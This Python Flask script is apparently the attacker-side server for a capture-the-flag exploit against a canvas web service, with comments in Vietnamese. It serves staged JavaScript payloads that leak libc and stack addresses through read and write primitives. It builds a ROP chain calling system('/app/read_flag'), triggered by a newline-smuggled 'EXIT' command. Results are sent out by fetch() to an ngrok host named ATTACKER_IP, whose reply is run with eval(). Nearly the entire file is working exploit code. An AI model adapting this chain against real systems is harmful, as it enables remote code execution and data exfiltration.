from flask import Flask, request
from flask_cors import CORS
from pwn import *
import json

app = Flask(__name__)
CORS(app)

# Load libc được cung cấp
libc = ELF('./libc.so.6')
libc_base = 0

ATTACKER_IP = "http://07f2-42-114-200-8.ngrok-free.app"

@app.route('/leak')
def leak():
    global libc_base
    fd = int(request.args.get('fd'))
    
    # Ở Glibc 2.34/2.36 Debian, offset từ base đến main_arena+96 thường là 0x21ac80 hoặc 0x219c80
    # Ta dùng mặt nạ (fd & 0xfffff) để tính tự động cho chắc chắn
    offset = fd & 0xfffff
    libc_base = fd - offset - 0x200000
    
    print(f"[+] Libc leak: {hex(fd)}")
    print(f"[+] Libc base: {hex(libc_base)}")
    
    environ_addr = libc_base + libc.sym['environ']
    
    # Stage 2 Payload - Leak Stack
    stage2 = f"""
    (async () => {{
        await cmd_create(3, 10, 10);
        await set_pointer(3, {environ_addr}n);
        let pix3 = await cmd_get(3);
        
        let f0 = parseInt(pix3[0], 16), f1 = parseInt(pix3[1], 16), f2 = parseInt(pix3[2], 16);
        let stack_top = BigInt((f0>>16)&0xff) | (BigInt((f0>>8)&0xff)<<8n) | (BigInt(f0&0xff)<<16n) | 
                        (BigInt((f1>>16)&0xff)<<24n) | (BigInt((f1>>8)&0xff)<<32n) | (BigInt(f1&0xff)<<40n) | 
                        (BigInt((f2>>16)&0xff)<<48n) | (BigInt((f2>>8)&0xff)<<56n);
        
        let scan_start = stack_top - 0x200n;
        await cmd_create(4, 50, 50);
        await set_pointer(4, scan_start);
        let pix4 = await cmd_get(4);
        
        fetch('{ATTACKER_IP}/stack?start=' + scan_start.toString(), {{
            method: 'POST', body: JSON.stringify(pix4)
        }}).then(async r => {{ eval(await r.text()); }});
    }})();
    """
    return stage2

@app.route('/stack', methods=['POST'])
def stack():
    start = int(request.args.get('start'))
    pix4 = json.loads(request.data)
    
    stack_bytes = bytearray()
    for p in pix4:
        val = int(p, 16)
        stack_bytes.extend([(val >> 16) & 0xff, (val >> 8) & 0xff, val & 0xff])
        
    main_ret_offset = -1
    # Tìm Return address trên stack (Trỏ ngược lại không gian Libc)
    for i in range(len(stack_bytes)-8, -1, -8):
        val = u64(stack_bytes[i:i+8])
        if libc_base < val < libc_base + 0x300000:
            main_ret_offset = i
            break
            
    main_ret_addr = start + main_ret_offset
    print(f"[+] main_ret found at: {hex(main_ret_addr)}")
    
    pop_rdi = libc_base + libc.search(asm('pop rdi; ret')).__next__()
    ret = pop_rdi + 1
    system = libc_base + libc.sym['system']
    cmd_addr = main_ret_addr + 32
    
    # ROP Chain 
    rop = p64(pop_rdi) + p64(cmd_addr) + p64(ret) + p64(system) + b"/app/read_flag\x00\x00"
    rop_js = "[" + ",".join(str(b) for b in rop) + "]"
    
    # Stage 3 Payload - ROP Execution
    stage3 = f"""
    (async () => {{
        await cmd_create(5, 10, 10);
        await set_pointer(5, {main_ret_addr}n);
        await write_memory(5, {rop_js});
        
        // Cố tình gửi lệnh EXIT để trigger ROP
        await fetch('/api/canvas/set', {{
            method: 'POST', headers: {{'Content-Type': 'application/json'}},
            body: JSON.stringify({{id: -1, x: 0, y: 0, color: "0x00\\nEXIT\\n"}})
        }});
        
        await new Promise(r => setTimeout(r, 500)); // Chờ thực thi
        
        let flag_full = "";
        for(let i=0; i<3; i++) {{
            let r = await fetch('/api/canvas/set', {{
                method: 'POST', headers: {{'Content-Type': 'application/json'}},
                body: JSON.stringify({{id: -1, x: 0, y: 0, color: "0x00"}})
            }});
            let data = await r.json();
            if(data.message) flag_full += data.message + "\\n";
        }}
        fetch('{ATTACKER_IP}/flag?val=' + encodeURIComponent(flag_full));
    }})();
    """
    return stage3

@app.route('/flag')
def flag():
    print(f"\n[!!!] FLAG IS: {request.args.get('val')}\n")
    return "OK"

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)